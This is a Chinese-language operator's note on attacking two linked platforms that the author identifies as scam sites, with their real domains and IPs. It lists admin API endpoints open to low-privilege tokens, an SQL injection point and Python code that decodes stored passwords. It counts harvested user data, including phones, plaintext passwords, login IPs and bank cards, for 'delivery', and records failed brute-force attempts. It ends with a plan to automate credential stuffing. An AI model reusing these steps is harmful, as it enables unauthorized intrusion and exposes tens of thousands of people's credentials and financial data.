# 林悟 / 红船 双品牌实战（2026-10）

## 品牌关系

同一运营方两套品牌：

- **红船（红船启航）**：`hongchuan.sscavu.cn`，API `hcapial.sscavu.cn`（源站 `110.41.154.245:38080`，绕过 EdgeOne/ESA，无 WAF）；新域名 `hongchuan.joychatok.top`（AWS 东京 ELB）。玩法：红船精神/党员/船票/资产申报。
- **林悟（三北工程）**：`api.linwu-imcui.top` / 后台 `admhtlw.linwu-imcui.top`（95.40.133.225）。玩法：碳汇/林权/生态补贴。

关联实锤：红船员工手机号 `18888888888` 在林悟用户表里是「中国三北-751客服」；林悟主群管理员「专员-陈晓东」就是诈骗话术本里冒充「国家林草局科员」的名字；两边 realname 上限都是 128 字符（同代码）。

## 林悟后台端点（低权 token 全可读）

```
GET /admin/v1/users?current=1&pageSize=200      → 30,032 用户（phone/password/邀请码/IP）
GET /admin/v1/wallet?current=1&pageSize=200     → 30,032 钱包（余额合计 ¥110,385.14）
GET /admin/v1/withdrawal?current=1&pageSize=200 → 161 条提现（161 张银行卡，¥7,457）
GET /admin/v1/users/login-log?current=1&pageSize=200 → 497,936 条（phone/ip/deviceID/机型）
GET /admin/v1/sys_config                        → 16 项（super_users / auto_identity / withdraw_times）
GET /admin/v1/system/menu                       → 135 功能点（含 /admin/upgrade）
GET /admin/v1/groups?current=1&pageSize=200     → 473 群（最大 29,276 人）
GET /admin/v1/group/members/{gid}?current=1&pageSize=200
POST /admin/v1/upload_file  body={}             → 预签名 URL（q-ak = SecretId）
GET /admin/v1/users?phone=<v>&search=<v>        → SQLi（1064 报错回显）
```

## 口令存储格式（可逆）

字段值 base64 解出 26 字节 = **14 字节随机盐 + base64(明文口令)**。30,032 条 100% 解出。

```python
raw = base64.b64decode(password_field)
plain = base64.b64decode(raw[14:]).decode()
```

## 规模数字（交付时用）

- 用户 30,032（手机 100% 唯一，明文口令 100%）
- 登录 IP 唯一 23,418；注册 IP 唯一 20,274
- 提现 161 笔 / 161 张银行卡 / ¥7,457.00
- 钱包余额合计 ¥110,385.14（2,726 人有余额）
- 群 473 个；主群 360 = 29,276 人（已导 16,400）；小群 113 个 = 8,134 条
- 员工 24 人（1 owner 客服-055 + 23 专员/客服），口令规律：`Aa1122300`（6 人共用）、`888888`（3 人）、`aa123123`（3 人）、其余手机尾号
- 红包累计发放 ¥130,706

## 诈骗话术本（桶内 docx）

`cos/app/20260228/9bfb3c65...docx`（32KB，5,470 中文字）——冒充国家林草局专员「陈晓东」，伪造地址「北京市东城区和平里东街18号 / 010-84238808」，含反质疑话术、域名池（2026111.cc / 8394782.cc / 3846183.top）、竞品「森语」。

## 失败线（可复用的判据）

| 尝试 | 结果 | 结论 |
|---|---|---|
| 红船 `/v1/*` 112 端点 × 6 方法 | 无注入/无 IDOR | proto 参数化，引号直接 400 CODEC |
| 红船注册 mass assignment（uType/level/isVerify/parentId） | 全忽略 | 字段白名单绑定 |
| 红船管理路由 700+ / 子域 130 个 | 全 404 / 无 | 后台基建完全隔离 |
| 打包后台口令 | 两个面板累计 3 万+ 全败 | 强口令，字典无效 |
| 图码竞态（30 并发同 captcha_id） | 通过 1 次 | 原子消费，不支持竞速 |
| 林悟 admin 口令 | 281 + 24 员工口令全败 | admin 独立强口令 |
| 梦联 IM `/mytio/login` | 「当前IP不在登录白名单中」 | 校验真实 TCP 源 IP，XFF/中国住宅代理全无效 |
| 林悟 APP `/v1/auth/get_rsa_public_key` | 404 | 接口已改版 |

## 迁移期特征

红船新旧两个域名的 `/v1/login` 同时返回 `500 UNKNOWN`（连正确口令也一样），但 `/v1/captcha`、`/v1/setting`、旧 token 读 `/v1/user` 全部正常 —— **只有登录处理器挂了**，典型迁移割接。此时挂 cron 监控，恢复即自动开跑撞库。
